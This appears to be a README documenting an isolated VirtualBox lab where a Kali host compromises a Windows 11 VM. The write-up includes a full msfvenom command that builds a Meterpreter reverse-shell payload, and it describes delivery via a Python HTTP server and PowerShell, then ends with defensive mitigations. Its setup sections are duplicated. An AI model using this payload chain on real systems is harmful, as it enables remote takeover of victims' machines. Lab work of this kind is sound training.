\# Isolated Windows 11 \& Kali Linux Cybersecurity Lab



A complete, end-to-end documentation of a local, isolated penetration testing lab built using Oracle VirtualBox.



\## 1. Windows 11 VM Setup \& OOBE Bypass

\* \*\*Registry Bypass:\*\* Modified the Windows Out-Of-Box Experience (OOBE) via Registry Editor (`Shift + F10`) to bypass forced internet and Microsoft account requirements.

\* \*\*Registry Keys Added:\*\* Created DWORD values for `BypassNRO` and `HideOnlineAccountScreens` set to `1`.

\* \*\*Local Account Creation:\*\* Created an offline local user profile named `NotPetya` with diagnostic privacy telemetry toggled off.



\## 2. Network Configuration \& Verification

\* \*\*Windows 11 IP:\*\* Verified static/dynamic internal IP address as `192.168.162.51` with no external gateway.

\* \*\*Kali Linux IP:\*\* Verified interface (`eth1`) IP address as `192.168.162.52` on the same internal network.



\## 3. Payload Generation (MSFvenom)

\* \*\*Exploit Crafting:\*\* Generated a custom 64-bit Windows Meterpreter reverse shell payload using MSFvenom on Kali Linux:

&#x20; `msfvenom -p windows/x64/meterpreter/reverse\_tcp LHOST=192.168.162.52 LPORT=4444 -f exe -o /tmp/payload.exe`



\## 4. Hosting \& Delivery

\* \*\*HTTP Server:\*\* Started a local Python web server (`python3 -m http.server 8000`) from Kali's temporary directory.

\* \*\*PowerShell Download:\*\* Used PowerShell on the Windows 11 target to download the executable via `Invoke-WebRequest`.



\## 5. Exploit Execution \& Listener

\* \*\*Metasploit Handler:\*\* Configured `exploit/multi/handler` inside `msfconsole` matching the payload, LHOST, and LPORT parameters.

\* \*\*Session Establishment:\*\* Executed the payload on the Windows target, successfully catching the callback and opening \*\*Meterpreter session 1\*\*.

# Windows & Kali Penetration Testing Lab

A complete, end-to-end documentation of a local, isolated penetration testing lab built using Oracle VirtualBox.

## 1. Prerequisites & Tools Used
* **Hypervisor:** Oracle VirtualBox
* **Attacker OS:** Kali Linux (Internal Network Interface `eth1`)
* **Target OS:** Windows 11 (Offline Local Account Build)
* **Frameworks:** Metasploit Framework (`msfvenom` & `msfconsole`)
* **Communication:** Python 3 HTTP Server & PowerShell

---

## 2. Windows 11 VM Setup & OOBE Bypass
* **Registry Bypass:** Modified the Windows Out-Of-Box Experience (OOBE) via Registry Editor (`Shift + F10`) to bypass forced internet and Microsoft account requirements.
* **Registry Keys Added:** Created DWORD values for `BypassNRO` and `HideOnlineAccountScreens` set to `1`.
* **Local Account Creation:** Created an offline local user profile named `NotPetya` with diagnostic privacy telemetry toggled off.

## 3. Network Configuration & Verification
* **Windows 11 IP:** Verified static/dynamic internal IP address as `192.168.162.51` with no external gateway.
* **Kali Linux IP:** Verified interface (`eth1`) IP address as `192.168.162.52` on the same internal network.

## 4. Payload Generation (MSFvenom)
* **Exploit Crafting:** Generated a custom 64-bit Windows Meterpreter reverse shell payload using MSFvenom on Kali Linux:
  `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.162.52 LPORT=4444 -f exe -o /tmp/payload.exe`

## 5. Hosting & Delivery
* **HTTP Server:** Started a local Python web server (`python3 -m http.server 8000`) from Kali's temporary directory.
* **PowerShell Download:** Used PowerShell on the Windows 11 target to download the executable via `Invoke-WebRequest`.

## 6. Exploit Execution & Listener
* **Metasploit Handler:** Configured `exploit/multi/handler` inside `msfconsole` matching the payload, LHOST, and LPORT parameters.
* **Session Establishment:** Executed the payload on the Windows target, successfully catching the callback and opening **Meterpreter session 1**.

---

## 7. Defense & Mitigation Strategies
To secure environments against this type of attack vector, several defensive layers should be implemented:
* **Endpoint Detection and Response (EDR):** Modern EDR solutions monitor process creation and behavior, identifying and quarantining unauthorized executables like reverse shell payloads before execution.
* **Firewall & Network Segmentation:** Implementing strict egress filtering blocks unauthorized outbound traffic and unusual communication ports (such as port `4444`) to prevent command-and-control callbacks.
* **Application Whitelisting:** Enforcing policies (such as AppLocker) ensures that users or scripts cannot execute binaries running out of temporary user-writable directories.



## Network Architecture & Traffic Flow

| Step | Source | Destination | Action / Protocol | Details |
| :--- | :--- | :--- | :--- | :--- |
| **1** | Kali Linux (`.52`) | Windows 11 (`.51`) | HTTP (Port 8000) | Hosting and downloading `payload.exe` via Python server and PowerShell |
| **2** | Windows 11 (`.51`) | Kali Linux (`.52`) | TCP (Port 4444) | Outbound reverse shell callback triggered upon payload execution |
| **3** | Kali Linux (`.52`) | Windows 11 (`.51`) | Meterpreter | Successful Command & Control (C2) session established |

```text
  +-----------------------+                    +-----------------------+
  |    Kali Linux (VM)    |                    |   Windows 11 (VM)     |
  |     Attacker Host     |                    |     Target Victim     |
  |   IP: 192.168.162.52  |                    |   IP: 192.168.162.51  |
  +-----------------------+                    +-----------------------+
              |                                             |
              |--- 1. Hosts payload.exe via HTTP port 8000->|
              |<-- 2. Downloads & executes payload ---------|
              |                                             |
              |<-- 3. Reverse TCP connection (Port 4444) ---|
              |    (Meterpreter Session Established)        |
